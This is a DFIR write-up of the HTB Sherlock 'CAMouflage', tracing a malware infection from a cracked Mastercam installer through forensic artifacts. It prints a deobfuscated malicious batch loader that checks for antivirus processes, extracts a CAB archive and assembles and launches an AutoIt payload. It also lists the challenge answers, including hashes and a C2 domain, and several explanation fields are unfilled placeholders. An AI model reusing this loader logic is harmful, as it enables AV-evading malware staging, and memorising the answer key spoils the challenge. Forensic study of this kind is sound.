---
layout: writeup
title: "CAMouflage — HTB Sherlock Writeup"
name: "CAMouflage"
category: "DFIR"
difficulty: "Easy"
platform: "HTB"
os: "Windows"
reading_time: 10
date: "2026-12-23 22:34:10 -05:00"
image: "/assets/images/writeups/camouflage/camouflage.png"
description: "An in-depth investigation of the CAMouflage sherlock from HackTheBox (HTB)"

#stuff
summary: "A newly launched campaign has been detected targeting multiple users utilizing cracked applications. We received an alert indicating unusual behavior from one of our user’s laptops and performed an initial triage. Your task is to conduct a deep dive investigation to determine the root cause and extent of the incident."

#stuff
overview_title: "Blind Analysis"
overview:
  - |
    Since the attack has something to do with cracked applications, I thought that we could find important stuff in the user's downloads history. I first started by going to the CAMouflage folder and renaming the C folder to logs, then i ran the command `kape --module !ezparser --msource logs --mdest outputs`. Then I navigated to outputs\SQLDatabases and opened the browsing history and the downloads csv files in TimelineExplorer. We can see that the user was looking for masterCam x9 full crack. In the chromium_downloads csv, we can see that the user downloaded a zip file called **Download Mastercam X9 Full Crack Pc.7z**. After correlating this info with the sherlock's overview saying a campaign is utilizing cracked applications, I decided that this had to be part of the attack.
  - |
    I opened the MFT.csv file and tried looking for the zip the user downloaded to see if there were any other files extracted other than the application. The only thing I saw was the prefetch file of the mastercam application which told us that the user probably deleted the archive and the executable. SO I decided to look through usnjournal.csv. I looked for mastercam by filtering for the name and saw that the executable was created at 18:33:58 (likely by extraction) so I decided to filter for other file creates around that timeframe for any other dropped files but there was none, then I thought that the files being dropped for persistence and the overall attack probably started after the user executed the application. And since I remembered seeing the prefetch of the application before, I knew that the file was executed atleast once. So I opened the prefetch.csv file and looked up mastercam. I saw that it was executed twice, the first time was on 18:34:19 and the second time on 18:35:47. Then I checked its Files Loaded coloumn and found ~10 files whose extension is wp5 and also I found cmd.exe meaning some code probably ran. Then I checked mft.csv and saw that all those files were created at the exact same time, about 6 seconds after the application was first executed. And after some time we see a file called mysql.wp5.bat being created and interestingly, it has the same **exact number of bytes as mysql.wp5 (a file likely dropped by mastercam).** After seeing that, I assumed that mastercam ran some batch code to duplicate mysql.wp5 and rename the duplicated file to mysql.wp5.bat and then execute it using command prompt. After checking the Files Loaded coloumn of cmd.exe, I saw mysql.wp5.bat, meaning that the batch file was loaded by command prompt. After that, the next thing we see being created in mft.csv is tasklist.pf, findstr.pf, multiple files at the exact second, extrac32.pf, moscow.com, and choice.pf. So then I decided to look at the code of mysql.wp5.bat. The files we were given did not contain the bat file, but since it has the same exact amount of bytes as mysql.wp5, I thought that it was a duplicate of it and that the code was probably the same. The bat file seemed to be obfuscated and filled with useless stuff, so I started deobfuscating it. 

  - |
    This is the simplified explanation of the code: it looks for keywords related to antivirus applications, creates a folder called 448887, play.wp5 was extracted using this command /Y Play.wp5 *.*, moscow.com was created under 448887 by copying multiple files, k.a3x was created by copying the wp5 files, moscow.com is executed and k.a3x is passed as an arguement. Below is my findings and also the results of my deobfuscation

#stuff
side_notes:
  - |
    Mastercam x9 executed at 18:34:19, creates multiple wp5 files, and runs command prompt which was likely the cause of the bat creation.
  - |
    mysql.wp5.bat looks for antivirus related applications, extracts play.wp5, creates a folder called 448887, creates moscow.com by copying the files dropped by mastercam, creates k.a3x by copying the files extracted from play.wp5.
  - |
    mysql.wp5.bat runs moscow.com and passes k.a3x as an argument

#stuff
cards:
  card1:
    terminal_title: "Deobfuscation"
    terminal_label: "Cmd"
    terminal_code1: "type deobfuscated_mysql.wp5.bat"
    terminal_output1: |-
      set Ten=5 & set Ballet=X & set Adventures=n & set Subsection=m & set Focusing=B & set Loaded=F & set Municipal=P & set Of=x & set Wide=c & set Letting=y & set Closest=9 & set Stopping=o & set Generation=K & set Tent=z & set Fastest=w & set Wow=1 & set Attending=g & set Climb=h & set Yu=C & set Warranty=2 & set Expired=8 & set Warranties=V & set Climate=d & set Dropped=U & set Launch=H & set Decor=O & set Data=W & set Unsigned=/ & set Interactive=6 & set Digit=L & set Taylor=k & set Washington=f & set Minimum=b & set Assured=. & set Tu=3

      set oAPkKvaBlQaxyRaxdUooCTLzBRRQfXVtixj=Moscow.com
      set PWFtGNjfw=
      set yIpWXmEeJiPlXYAAmcMkIlfSPB=5

      tasklist | findstr /I "opssvc wrsa" & if not errorlevel 1 ping -n 192 127.0.0.1

      set /a Wing=448887

      tasklist | findstr "bdservicehost SophosHealth AvastUI AVGUI nsWscSvc ekrn" & if not errorlevel 1 set oAPkKvaBlQaxyRaxdUooCTLzBRRQfXVtixj=AutoIt3.exe & set PWFtGNjfw=.a3x & set yIpWXmEeJiPlXYAAmcMkIlfSPB=300

      md 448887

      extrac32 /Y Play.wp5 *.*

      set /p ="MZ" > 448887\Moscow.com <nul

      findstr /V "Surplus" Balls >> 448887\Moscow.com

      copy /b 448887\Moscow.com + Hell +  + Theology + Thanksgiving + Subsequently + AnalyzeMechanisms + Dawn + Draws + Appreciated + Investors 448887\Moscow.com

      cd 448887

      copy /b ..\Runner.wp5 + ..\Art.wp5 + ..\Gba.wp5 + ..\Romania.wp5 + ..\Refugees.wp5 + ..\Authorization.wp5 + ..\Lock.wp5 K.a3x

      start Moscow.com K.a3x

      cd ..

      choice /d n /t 300

  card2:
    card_title: "question 01"
    question: "based on forensic artifacts, at what precise timestamp did the user first execute the cracked app installer?"
    answer: "2025-06-21 18:34:19"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card3:
    card_title: "question 02"
    question: "when did the installer process terminate?"
    answer: "2025-06-21 18:36:52"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card4:
    card_title: "question 03"
    question: "what was the first file dropped by the malware post-installation?"
    answer: "mysql.wp5"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card5:
    card_title: "question 04"
    question: "what is the sha-256 hash of the .cab archive extracted during execution?"
    answer: "35efc15a41cf54a51703711e0b117b1899e4698bed1a4fdae638ebb7a3a190e0"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card6:
    card_title: "question 05"
    question: "what command did the malware use to extract content files from that .cab file?"
    answer: "extrac32 /y play.wp5 *.*"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card7:
    card_title: "question 06"
    question: "during execution, the malware performed av/edr checks. how many security product-related strings did it search for in memory or processes?"
    answer: "6"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card8:
    card_title: "question 07"
    question: "after the batch file was executed, what was the name of the process that ran?"
    answer: "moscow.com"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card9:
    card_title: "question 08"
    question: "what is the original name for that process?"
    answer: "autoit3.exe"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card10:
    card_title: "question 09"
    question: "what is the sha-256 hash of the file loaded by the above identified process?"
    answer: "2b3d1561b9ae7fa2bd3f09dee28a327b5647a908113945cd2a943134822d18d0"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  card11:
    card_title: "question 10"
    question: "what is the c2 domain name address contacted by the malware?"
    answer: "crowfza.xyz"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text

  
#stuff
notes:
  - |
    Text

#stuff
configure:
  prompt: "c:\\htb\\sherlocks\\CAMouflage\\outputs>"

#<img src="/assets/images/writeups/camouflage/brutus.png" loading="lazy">
---
{% include writeup-data.html %}
